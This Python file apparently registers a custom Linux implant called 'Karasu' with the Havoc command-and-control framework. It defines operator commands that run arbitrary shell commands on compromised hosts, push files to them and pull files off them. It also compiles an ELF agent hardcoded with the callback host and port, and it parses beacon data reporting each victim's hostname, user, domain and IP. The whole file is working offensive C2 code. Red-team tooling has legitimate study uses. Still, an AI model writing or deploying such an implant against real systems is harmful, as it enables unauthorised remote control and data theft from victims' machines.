import os
from base64 import b64decode

from havoc.service import HavocService
from havoc.agent import *

COMMAND_REGISTER  = 0x100
COMMAND_GET_JOB   = 0x101
COMMAND_NO_JOB    = 0x102
COMMAND_SHELL     = 0x152
COMMAND_UPLOAD    = 0x153
COMMAND_DOWNLOAD  = 0x154
COMMAND_EXIT      = 0x155
COMMAND_OUTPUT    = 0x200

SCRIPT_DIR = os.path.dirname(os.path.abspath(__file__))

# ====================
# ===== Commands =====
# ====================

class CommandShell(Command):
    CommandId   = COMMAND_SHELL
    Name        = "shell"
    Description = "execute a shell command via /bin/sh -c"
    Help        = ""
    NeedAdmin   = False
    Mitr        = []
    Params      = [
        CommandParam(name="commands", is_file_path=False, is_optional=False)
    ]

    def job_generate(self, arguments: dict) -> bytes:
        task = Packer()
        task.add_int(self.CommandId)
        task.add_data("/bin/sh -c " + arguments["commands"])
        return task.get_buffer()


class CommandUpload(Command):
    CommandId   = COMMAND_UPLOAD
    Name        = "upload"
    Description = "upload a file to the target"
    Help        = ""
    NeedAdmin   = False
    Mitr        = []
    Params      = [
        CommandParam(name="local_file",  is_file_path=True,  is_optional=False),
        CommandParam(name="remote_file", is_file_path=False, is_optional=False),
    ]

    def job_generate(self, arguments: dict) -> bytes:
        task        = Packer()
        remote_file = arguments["remote_file"]
        file_data   = b64decode(arguments["local_file"])
        task.add_int(self.CommandId)
        task.add_data(remote_file)
        task.add_data(file_data)
        return task.get_buffer()


class CommandDownload(Command):
    CommandId   = COMMAND_DOWNLOAD
    Name        = "download"
    Description = "download a file from the target"
    Help        = ""
    NeedAdmin   = False
    Mitr        = []
    Params      = [
        CommandParam(name="remote_file", is_file_path=False, is_optional=False),
    ]

    def job_generate(self, arguments: dict) -> bytes:
        task        = Packer()
        remote_file = arguments["remote_file"]
        task.add_int(self.CommandId)
        task.add_data(remote_file)
        return task.get_buffer()


class CommandExit(Command):
    CommandId   = COMMAND_EXIT
    Name        = "exit"
    Description = "terminate the Karasu agent"
    Help        = ""
    NeedAdmin   = False
    Mitr        = []
    Params      = []

    def job_generate(self, arguments: dict) -> bytes:
        task = Packer()
        task.add_int(self.CommandId)
        return task.get_buffer()


# =======================
# ===== Agent Class =====
# =======================

class Karasu(AgentType):
    Name        = "Karasu"
    Author      = "@bbuddha"
    Version     = "0.1"
    Description = "Karasu - minimal Linux agent for Mugen (Havoc GPL-3.0)"
    MagicValue  = 0x6b617275  # 'karu'

    Arch = ["x64"]

    Formats = [
        {"Name": "Linux ELF", "Extension": "elf"},
    ]

    BuildingConfig = {
        "Sleep": "3"
    }

    Commands = [
        CommandShell(),
        CommandUpload(),
        CommandDownload(),
        CommandExit(),
    ]

    def generate(self, config: dict) -> None:
        client_id = config["ClientID"]
        listener  = config["Options"]["Listener"]
        host      = listener.get("HostBind") or listener.get("Hosts", ["127.0.0.1"])[0]
        port      = int(listener.get("PortConn") or listener.get("PortBind", 80))
        sleep     = int(config["Config"].get("Sleep", 3))
        ua        = listener.get("UserAgent", "Mozilla/5.0").replace('"', '\\"').replace('\\', '\\\\')

        agent_dir  = os.path.join(SCRIPT_DIR, "Agent")
        config_h   = os.path.join(agent_dir, "Include", "Config.h")

        with open(config_h, "w") as f:
            f.write(f'''#ifndef CONFIG_H
#define CONFIG_H

#define CONFIG_HOST        "{host}"
#define CONFIG_PORT        {port}
#define CONFIG_SLEEP       {sleep}
#define CONFIG_USER_AGENT  "{ua}"
#define KARASU_MAGIC_VALUE 0x6b617275

#endif
''')

        self.builder_send_message(client_id, "Info",
                                  f"Building Karasu ({host}:{port}, sleep={sleep}s)...")

        ret = os.system(f"make -C {agent_dir} clean 2>&1 && make -C {agent_dir} 2>&1")

        if ret != 0:
            self.builder_send_message(client_id, "Error", "make failed")
            return

        elf_path = os.path.join(agent_dir, "Bin", "karasu")
        try:
            with open(elf_path, "rb") as f:
                data = f.read()
            self.builder_send_message(client_id, "Info",
                                      f"Build OK: {len(data)} bytes")
            self.builder_send_payload(client_id, "karasu.elf", data)
        except FileNotFoundError:
            self.builder_send_message(client_id, "Error",
                                      f"ELF not found at {elf_path}")

    def response(self, response: dict) -> bytes:
        agent_header   = response["AgentHeader"]
        agent_response = b64decode(response["Response"])
        parser         = Parser(agent_response, len(agent_response))
        command        = parser.parse_int()

        if response["Agent"] is None:
            if command == COMMAND_REGISTER:
                print("[*] COMMAND_REGISTER")

                register_info = {
                    "AgentID"           : parser.parse_int(),
                    "Hostname"          : parser.parse_str(),
                    "Username"          : parser.parse_str(),
                    "Domain"            : parser.parse_str(),
                    "InternalIP"        : parser.parse_str(),
                    "Process Path"      : parser.parse_str(),
                    "Process ID"        : str(parser.parse_int()),
                    "Process Parent ID" : str(parser.parse_int()),
                    "Process Arch"      : parser.parse_int(),
                    "Process Elevated"  : parser.parse_int(),
                    "OS Build"          : ".".join(str(parser.parse_int()) for _ in range(5)),
                    "OS Arch"           : parser.parse_int(),
                    "Sleep"             : parser.parse_int(),
                }

                print(f"[*] RegisterInfo: {register_info}")

                register_info["Process Name"] = register_info["Process Path"].split("/")[-1]
                register_info["OS Version"]   = f"Linux {register_info['OS Build']}"

                arch_map = {0: "Unknown", 2: "x64", 1: "x86", 3: "ARM64", 9: "x64/AMD64"}
                register_info["OS Arch"]      = arch_map.get(register_info["OS Arch"], "Unknown")
                register_info["Process Arch"] = arch_map.get(register_info["Process Arch"], "Unknown")

                self.register(agent_header, register_info)
                return (register_info["AgentID"] & 0xFFFFFFFF).to_bytes(4, "little")

            else:
                print(f"[-] Unexpected command on unregistered agent: 0x{command:x}")

        else:
            agent_id = response["Agent"]["NameID"]

            if command == COMMAND_GET_JOB:
                print("[*] COMMAND_GET_JOB")
                tasks = self.get_task_queue(response["Agent"])
                if len(tasks) == 0:
                    tasks = COMMAND_NO_JOB.to_bytes(4, "little")
                print(f"[*] Tasks: {tasks.hex()}")
                return tasks

            elif command == COMMAND_OUTPUT:
                output = parser.parse_str()
                print(f"[*] Output:\n{output}")
                self.console_message(agent_id, "Good", "Output:", output)

            elif command == COMMAND_UPLOAD:
                file_size = parser.parse_int()
                file_name = parser.parse_str()
                self.console_message(agent_id, "Good",
                                     f"File uploaded: {file_name} ({file_size} bytes)", "")

            elif command == COMMAND_DOWNLOAD:
                file_name    = parser.parse_str()
                file_content = parser.parse_bytes()
                self.console_message(agent_id, "Good",
                                     f"File downloaded: {file_name} ({len(file_content)} bytes)", "")
                self.download_file(agent_id, file_name, len(file_content), file_content)

            else:
                self.console_message(agent_id, "Error",
                                     f"Unknown command: 0x{command:04x}", "")

        return b""


def main():
    karasu = Karasu()

    print("[*] Connecting to Mugen teamserver...")
    service = HavocService(
        endpoint="wss://127.0.0.1:40056/service-endpoint",
        password="service-password"
    )

    print("[*] Registering Karasu agent type...")
    service.register_agent(karasu)


if __name__ == "__main__":
    main()
